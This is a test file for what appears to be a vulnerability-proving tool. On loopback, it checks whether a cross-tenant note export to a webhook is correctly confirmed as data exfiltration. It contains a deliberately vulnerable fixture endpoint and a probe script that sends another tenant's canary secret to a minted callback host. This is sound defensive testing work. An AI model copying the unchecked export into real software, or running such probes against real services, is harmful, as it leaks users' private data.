/**
 * A reply the broker cut never proves that its reader did not see the secret (hermetic loopback, `$0`, < 5s).
 *
 * In the clean twin every tenant may read a shared note, so exporting it to a callback leaks nothing. When alice's read of
 * bob's note comes back in an encoding the gateway cannot decode, the host records an empty body marked as cut. The
 * `egress_exfil` kernel once read that as "alice never saw the secret" and confirmed the by-design export.
 *
 * Real target, broker, canary broker, prove host and kernel; the TP twin keeps an owner's own cut read harmless.
 */
import assert from 'node:assert/strict'
import { describe, it, type TestContext } from 'node:test'
import { labEgressPreambleHeaderLine } from '../src/server/boundary/transport/canary-broker-egress-capture.ts'
import { CanaryBroker } from '../src/server/boundary/transport/canary-broker.ts'
import '../src/server/storage/oob-relay.ts'
import { bindBrokerOobCustody } from '../src/server/verify/coding-prove/oob/carrier-mint.ts'
import { OOB_DIRECT_TARGET } from '../src/server/verify/coding-prove/oob/custody-snapshot.ts'
import { PROVE_OOB_DRAIN_WINDOW } from '../src/server/verify/coding-prove/oob/custody-session.ts'
import { listenDisposable } from './helpers/disposable.ts'
import { LOOPBACK_RUN_ID, loopbackProveHost } from './helpers/universal-prove-loopback.ts'

// The fixture is this suite's own 127.0.0.1 listener: the broker admits its writes as a local lab target.
process.env.KOVO_ALLOW_LOCAL_LAB = '1'

const PERSONAS = [
  { handle: 'alice', tenant: 't-a', role: 'member', token: 'sess-alice-41d7c09be2' },
  { handle: 'bob', tenant: 't-b', role: 'member', token: 'sess-bob-7f3a5e81c6' },
]
const pause = (ms: number) => new Promise(done => setTimeout(done, ms))

interface Target {
  /** `shared`: every tenant may read and export a note (clean); `export_unchecked`: reads are owner-only, exports are not. */
  readonly policy: 'shared' | 'export_unchecked'
  /** `undecodable`: a note read answers in a content encoding the gateway cannot decode, so its capture is cut. */
  readonly reads: 'plain' | 'undecodable'
}

async function notesApp(t: TestContext, { policy, reads }: Target): Promise<string> {
  const notes = new Map<string, { readonly owner: string; readonly body: string }>()
  const { origin } = await listenDisposable(t, (req, res) => {
    let raw = ''
    req.on('data', c => (raw += String(c)))
    req.on('end', () => {
      const reply = (status: number, body: unknown, headers: Record<string, string> = {}) => {
        res.writeHead(status, { 'content-type': 'application/json', ...headers })
        res.end(JSON.stringify(body))
      }
      const serve = async (): Promise<void> => {
        const actor = PERSONAS.find(p => p.token === req.headers['x-fixture-session'])?.handle
        if (!actor) return reply(401, { error: 'unauthorized' })
        const json = JSON.parse(raw || '{}') as Record<string, unknown>
        if (req.method === 'POST' && req.url === '/api/notes') {
          const id = `n${notes.size + 1}`
          notes.set(id, { owner: actor, body: String(json['body']) })
          return reply(201, { id })
        }
        if (req.method === 'GET') {
          const note = notes.get(String(req.url).replace('/api/notes/', ''))
          if (!note || (policy !== 'shared' && note.owner !== actor))
            return reply(404, { error: 'not_found' })
          const encoding = reads === 'undecodable' ? { 'content-encoding': 'x-fixture' } : undefined
          return reply(200, { body: note.body }, encoding)
        }
        const note = notes.get(String(json['noteId']))
        if (!note) return reply(404, { error: 'not_found' })
        // The lab egress sink stamps the host-HMAC'd preamble on the target's outbound callback.
        const line = { runId: LOOPBACK_RUN_ID, containerId: 'c1', connId: 'k1' }
        const [name = '', value = ''] = labEgressPreambleHeaderLine(line).trim().split(': ')
        await pause(5)
        const hit = await fetch(String(json['webhook']), {
          method: 'POST',
          headers: { 'content-type': 'application/json', [name]: value },
          body: JSON.stringify({ exported: note.body }),
          signal: AbortSignal.timeout(2_000),
        })
        await hit.text()
        await pause(5)
        reply(202, { ok: true })
      }
      serve().catch((err: unknown) => reply(500, { error: String(err) }))
    })
  })
  return origin
}

/** bob seeds a note, `reader` reads it, then alice exports her own note (the silent control) and bob's (the probe). */
async function proveExport(t: TestContext, target: Target, reader: 'alice' | 'bob') {
  const broker = new CanaryBroker()
  await broker.startListener({ host: '127.0.0.1', port: 0 })
  t.after(async () => {
    await broker.stopListener()
    broker.closeOob()
  })
  const origin = await notesApp(t, target)
  const { host, counters } = loopbackProveHost(t, origin, PERSONAS, {
    oobCustody: bindBrokerOobCustody(broker, LOOPBACK_RUN_ID, origin, OOB_DIRECT_TARGET),
    hopSpacing: 'distinct_ms',
  })
  // A silent token otherwise waits out the full drain window.
  using _narrowed = PROVE_OOB_DRAIN_WINDOW.narrowForTests(400)
  const out = await host.runProofScript({
    oracle: 'egress_exfil',
    script: `
const a = kovo.user('alice')
const seeded = await kovo.control('victimSetup', () =>
  kovo.user('bob').fetch('/api/notes', { method: 'POST', json: { body: kovo.mint('victimCanary') } }))
const { id } = await seeded.json()
const own = await (await a.fetch('/api/notes', { method: 'POST', json: { body: 'own note' } })).json()
await kovo.user('${reader}').fetch('/api/notes/' + id)
const exportNote = noteId =>
  a.fetch('/api/export', { method: 'POST', json: { noteId, webhook: kovo.mint('oobCanary') } })
await kovo.control(() => exportNote(own.id))
await kovo.probe(() => exportNote(id))`,
  })
  return { out, counters, dump: JSON.stringify({ out, counters: [...counters] }) }
}

describe('egress_exfil: a cut reply is no proof that its reader never saw the secret', () => {
  for (const [reads, code] of [
    ['plain', 'egress_exfil_secret_public'],
    ['undecodable', 'egress_exfil_reply_cut'],
  ] as const) {
    it(`clean twin: a's by-design read of the exported note (${reads}) never confirms (0 FP)`, async t => {
      const { out, counters, dump } = await proveExport(t, { policy: 'shared', reads }, 'alice')
      assert.equal(out.confirmed, false, dump)
      assert.equal(out.reasonCode, code, dump)
      assert.equal(counters.get(`coding_prove.egress_exfil.${code}`), 1, dump)
      assert.equal(counters.has('coding_prove.egress_exfil.confirmed'), false, dump)
    })
  }

  it("TP twin: the owner's own cut read leaves the cross-tenant export confirmed", async t => {
    const target = { policy: 'export_unchecked', reads: 'undecodable' } as const
    const { out, counters, dump } = await proveExport(t, target, 'bob')
    assert.equal(out.confirmed, true, dump)
    assert.equal(counters.get('coding_prove.egress_exfil.confirmed'), 2, dump)
  })
})
